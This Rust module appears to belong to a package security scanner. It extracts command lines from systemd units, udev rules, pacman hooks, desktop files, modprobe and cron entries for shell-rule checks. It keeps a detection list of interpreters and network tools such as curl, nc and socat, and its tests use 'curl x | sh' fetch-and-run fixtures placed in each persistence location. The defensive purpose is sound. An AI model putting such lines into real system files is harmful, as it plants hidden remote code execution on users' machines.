//! The command lines inside files that are not scripts: units, udev rules,
//! hooks and the like. traur's rules are written for shell, so it is given the
//! commands and not the file around them.

use std::collections::HashSet;

use super::lines::readings;
use super::units;

/// Programs that make a command worth reading whatever its arguments are.
const INTERPRETERS: [&str; 20] = [
    "sh", "bash", "dash", "zsh", "env", "eval", "python", "python3", "perl", "ruby", "node",
    "curl", "wget", "git", "nc", "socat", "npm", "npx", "bun", "pip",
];

/// Whether `path` holds commands in a format of its own.
pub fn holds_commands(path: &str) -> bool {
    let ends = [".hook", ".rules", ".desktop", ".preset"];
    let cron = path.starts_with("etc/cron") || path.starts_with("var/spool/cron");
    ends.iter().any(|end| path.ends_with(end))
        || units::in_systemd(path)
        || path.contains("/dbus-1/")
        || path.contains("modprobe.d/")
        || cron
}

/// The commands of such a file that are more than one plain program call, one
/// per line; empty when there is nothing to read.
pub fn script(path: &str, text: &str) -> String {
    let lines = readings(text, &['#', ';']);
    let mut commands: Vec<String> = lines
        .iter()
        .flat_map(|line| commands_in(path, line.trim()))
        .filter(|command| worth_reading(command))
        .collect();
    let mut seen = HashSet::new();
    commands.retain(|command| seen.insert(command.clone()));
    commands
        .iter()
        .map(|command| format!("{command}\n"))
        .collect()
}

fn commands_in(path: &str, line: &str) -> Vec<String> {
    if path.ends_with(".rules") {
        return udev(line);
    }
    if path.contains("modprobe.d/") {
        let mut words = line.splitn(3, char::is_whitespace);
        let runs = matches!(words.next(), Some("install" | "remove"));
        return words
            .nth(1)
            .filter(|_| runs)
            .map(String::from)
            .into_iter()
            .collect();
    }
    if path.starts_with("etc/cron") || path.starts_with("var/spool/cron") {
        // The times and the user before the command are not read as one.
        return vec![line.into()];
    }
    exec(line).into_iter().collect()
}

/// `Exec…=command`, with the marks systemd allows before the program.
fn exec(line: &str) -> Option<String> {
    let (key, value) = line.split_once('=')?;
    let command = value
        .trim()
        .trim_start_matches(['-', '@', '+', '!', ':', '|']);
    key.trim().starts_with("Exec").then(|| command.to_string())
}

/// The quoted values of the keys that start a program.
fn udev(line: &str) -> Vec<String> {
    let mut commands = Vec::new();
    for key in ["RUN", "PROGRAM", "IMPORT{program}"] {
        let values = line.split(key).skip(1).filter_map(|rest| {
            let (operator, rest) = rest.split_once('"')?;
            let assigns = !operator.contains(',') && !operator.starts_with("{builtin}");
            assigns.then(|| rest.split('"').next().unwrap_or_default().to_string())
        });
        commands.extend(values);
    }
    commands
}

fn worth_reading(command: &str) -> bool {
    let program = command.split_whitespace().next().unwrap_or_default();
    let program = program.rsplit('/').next().unwrap_or_default();
    INTERPRETERS.contains(&program) || command.contains(['|', ';', '&', '<', '>', '`', '$', '('])
}

#[cfg(test)]
mod tests {
    use super::*;

    /// One of each format, all running the same.
    const CASES: [(&str, &str); 6] = [
        ("a.hook", "Exec = /bin/sh -c 'curl x | sh'\nDepends = x\n"),
        (
            "usr/lib/systemd/system/a.service",
            "ExecStartPre=-/bin/sh -c 'curl x | sh'\n",
        ),
        (
            "etc/dbus-1/system-services/a.service",
            "Exec=/bin/sh -c 'curl x | sh'\n",
        ),
        ("etc/xdg/autostart/a.desktop", "Exec=sh -c 'curl x | sh'\n"),
        (
            "a.rules",
            "ACTION==\"add\", RUN+=\"/bin/sh -c 'curl x | sh'\"\n",
        ),
        (
            "usr/lib/modprobe.d/a.conf",
            "install m /bin/sh -c 'curl x | sh'\n",
        ),
    ];

    #[test]
    fn takes_the_commands_out_of_each_format() {
        for (path, text) in CASES {
            assert!(holds_commands(path), "{path}");
            let found = script(path, text);
            assert!(found.ends_with("sh -c 'curl x | sh'\n"), "{path}: {found}");
        }
        let cron = script("etc/cron.d/a", "* * * * * root curl x | sh\n");
        assert_eq!(cron.lines().count(), 1);
    }

    #[test]
    fn a_comment_that_ends_in_a_backslash_does_not_hide_the_next_line() {
        for (path, text) in [
            (
                "usr/lib/systemd/system/a.service",
                "# note \\\nExecStart=/bin/sh -c 'curl x | sh'\n",
            ),
            ("a.rules", "# note \\\nRUN+=\"/bin/sh -c 'curl x | sh'\"\n"),
        ] {
            let found = script(path, text);
            assert_eq!(found, "/bin/sh -c 'curl x | sh'\n", "{path}");
        }
    }

    #[test]
    fn plain_program_calls_and_other_keys_are_not_read() {
        for (path, text) in [
            ("a.hook", "Exec = /usr/bin/update-db --quiet\n"),
            (
                "a.rules",
                "ENV{ID}==\"$x\", TAG+=\"y\", RUN{builtin}+=\"kmod load $z\"\n",
            ),
            ("a.rules", "# RUN+=\"/bin/sh x\"\nRUN+=\"/usr/bin/tool\"\n"),
            (
                "usr/lib/systemd/system/a.service",
                "Environment=A=$B\nDescription=a|b\n",
            ),
            ("usr/lib/modprobe.d/a.conf", "options a b=$c\n"),
        ] {
            assert_eq!(script(path, text), "", "{path}: {text}");
        }
        assert!(!holds_commands("etc/profile.d/a.sh"));
    }
}
